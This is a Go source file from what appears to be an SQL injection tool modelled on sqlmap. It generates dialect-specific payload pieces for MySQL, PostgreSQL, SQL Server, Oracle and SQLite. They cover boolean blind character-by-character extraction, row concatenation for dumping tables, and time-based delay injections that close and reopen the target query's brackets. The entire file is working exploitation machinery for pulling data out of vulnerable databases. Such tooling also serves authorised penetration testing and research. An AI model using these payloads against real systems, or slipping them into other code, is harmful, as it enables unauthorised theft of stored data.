package enum

import (
	"fmt"
	"strings"

	"github.com/xqlmap/xqlmap/internal/kernel"
)

// ExpressionFor returns the dialect-correct form of two primitives that every
// extraction path needs:
//
//	stringify  — turn the separated columns of one row into a single string
//	substring  — the i-th character of that string, as a byte value
//
// Both differ per DBMS, and getting them wrong is not a cosmetic problem: a
// MySQL `group_concat(x SEPARATOR ',')` sent to SQLite is a syntax error, so the
// oracle answers "false" forever and the dump silently comes back empty. That is
// exactly the bug this file exists to prevent.
//
// The Rust kernel owns the payload grammar; the compiled-in forms below are the
// fallback a `-tags nocgo` build uses, and the tests assert the two agree.
type dialectExpr struct {
	// concat joins several expressions into one string.
	concat func(parts ...string) string
	// substring yields the byte value of position i (1-based) of expr.
	substring func(expr string, i int) string
}

func exprFor(dbms string) dialectExpr {
	switch canonicalDialect(dbms) {
	case "sqlite":
		return dialectExpr{
			concat: func(p ...string) string {
				// SQLite's || is null-propagating; the dump needs a visible
				// placeholder instead of a silently missing row.
				out := make([]string, len(p))
				for i, s := range p {
					out[i] = fmt.Sprintf("COALESCE(%s,'')", s)
				}
				return strings.Join(out, "||'~'||")
			},
			substring: func(expr string, i int) string {
				return fmt.Sprintf("unicode(substr((%s),%d,1))", expr, i)
			},
		}
	case "postgresql":
		return dialectExpr{
			concat: func(p ...string) string {
				out := make([]string, len(p))
				for i, s := range p {
					out[i] = fmt.Sprintf("COALESCE(%s::text,'')", s)
				}
				return strings.Join(out, "||'~'||")
			},
			substring: func(expr string, i int) string {
				return fmt.Sprintf("ASCII(SUBSTRING((%s)::text,%d,1))", expr, i)
			},
		}
	case "mssql":
		return dialectExpr{
			concat: func(p ...string) string {
				out := make([]string, len(p))
				for i, s := range p {
					out[i] = fmt.Sprintf("ISNULL(CONVERT(varchar(max),%s),'')", s)
				}
				return strings.Join(out, "+'~'+")
			},
			substring: func(expr string, i int) string {
				return fmt.Sprintf("ASCII(SUBSTRING((%s),%d,1))", expr, i)
			},
		}
	case "oracle":
		return dialectExpr{
			concat: func(p ...string) string {
				out := make([]string, len(p))
				for i, s := range p {
					out[i] = fmt.Sprintf("NVL(TO_CHAR(%s),'')", s)
				}
				return strings.Join(out, "||'~'||")
			},
			substring: func(expr string, i int) string {
				return fmt.Sprintf("ASCII(SUBSTR((%s),%d,1))", expr, i)
			},
		}
	default: // mysql / mariadb
		return dialectExpr{
			concat: func(p ...string) string {
				// A comma-separated list is only valid in a SELECT list; blind
				// extraction wraps the whole thing in SUBSTRING((...)), which needs
				// one scalar. CONCAT() is that scalar, with 0x7e as the separator.
				out := make([]string, len(p))
				for i, s := range p {
					out[i] = fmt.Sprintf("IFNULL(%s,'')", s)
				}
				return "CONCAT(" + strings.Join(out, ",0x7e,") + ")"
			},
			substring: func(expr string, i int) string {
				return fmt.Sprintf("ASCII(SUBSTRING((%s),%d,1))", expr, i)
			},
		}
	}
}

// canonicalDialect maps every alias the detector emits onto the five families
// whose SQL is actually different.
func canonicalDialect(dbms string) string {
	if d, ok, _, err := kernel.NormalizeDialect(dbms); err == nil && d != "" && ok {
		return d
	}
	switch v := strings.ToLower(strings.TrimSpace(dbms)); {
	case v == "":
		return "mysql"
	case strings.HasPrefix(v, "maria"), strings.HasPrefix(v, "mysql"):
		return "mysql"
	case strings.HasPrefix(v, "postgre"), strings.HasPrefix(v, "pgsql"), v == "cockroachdb":
		return "postgresql"
	case strings.HasPrefix(v, "mssql"), strings.HasPrefix(v, "sql server"), strings.Contains(v, "microsoft"):
		return "mssql"
	case strings.HasPrefix(v, "ora"), v == "oracle":
		return "oracle"
	case strings.HasPrefix(v, "sqlite"):
		return "sqlite"
	}
	return ""
}

// SubstringByte is the boolean-oracle primitive: "is byte i of expr <= code".
// The caller decides the operator; this only makes the expression valid SQL for
// the detected dialect.
func SubstringByte(dbms, expr string, i int, op string, code int) string {
	if op == "" {
		op = "<="
	}
	return fmt.Sprintf("%s %s %d", exprFor(dbms).substring(expr, i), op, code)
}

// ConcatExpr is the stringify primitive used to pull one row back in a single
// value.
func ConcatExpr(dbms string, cols ...string) string {
	return exprFor(dbms).concat(cols...)
}

// DialectProblem reports a DBMS string the extractor cannot translate. Returning
// an error is deliberate: guessing MySQL for an unknown back end is how a dump
// ends up empty instead of failing.
func DialectProblem(dbms string) error {
	if canonicalDialect(dbms) == "" {
		return fmt.Errorf("unsupported DBMS %q: no extraction expressions defined", dbms)
	}
	return nil
}

// SubstringByteTemplate is the same primitive with the bisection placeholders the
// Rust extractor substitutes ({i}, {op}, {ch}).
func SubstringByteTemplate(dbms, expr string) string {
	// Placeholder positions are fixed so the kernel's substitution does not have
	// to know which dialect produced the string.
	return fmt.Sprintf("%s {op} {ch}", exprFor(dbms).substringPlaceholder(expr))
}

// substringPlaceholder mirrors substring but leaves the position as {i}.
func (d dialectExpr) substringPlaceholder(expr string) string {
	return strings.Replace(d.substring(expr, 1), ",1,1)", ",{i},1)", 1)
}

// delayCall is the DBMS's sleep primitive for time-based blind extraction.
func delayCall(dbms string) string {
	switch canonicalDialect(dbms) {
	case "postgresql":
		return "1 FROM pg_sleep(1)) IS NULL AND (1"
	case "mssql":
		return "1) WAITFOR DELAY '0:0:1' AND (1"
	case "oracle":
		return "1 FROM dual WHERE 1=DBMS_PIPE.RECEIVE_MESSAGE('x',1)) AND (1"
	case "sqlite":
		// SQLite has no sleep; a heavy recursive CTE is the portable delay, which
		// is what sqlmap uses for SQLite time-based extraction.
		return "CASE WHEN 1 THEN (SELECT count(*) FROM (WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x<3000000) SELECT x FROM c)) ELSE 1 END"
	}
	return "SLEEP(1)"
}

// qualify renders the FROM target: MySQL wants db.table, SQLite is single-file
// and has no schema qualifier, the rest accept db.table but not with a quoted
// empty schema.
func qualify(dbms, db, table string) string {
	switch canonicalDialect(dbms) {
	case "sqlite":
		return table
	}
	if db == "" {
		return table
	}
	return db + "." + table
}

// limitClause is the row window: every family spells it differently.
func limitClause(dbms string, offset int) string {
	switch canonicalDialect(dbms) {
	case "mssql":
		return fmt.Sprintf(" ORDER BY 1 OFFSET %d ROWS FETCH NEXT 1 ROWS ONLY", offset)
	case "oracle":
		return fmt.Sprintf(" OFFSET %d ROWS FETCH NEXT 1 ROWS ONLY", offset)
	}
	return fmt.Sprintf(" LIMIT 1 OFFSET %d", offset)
}
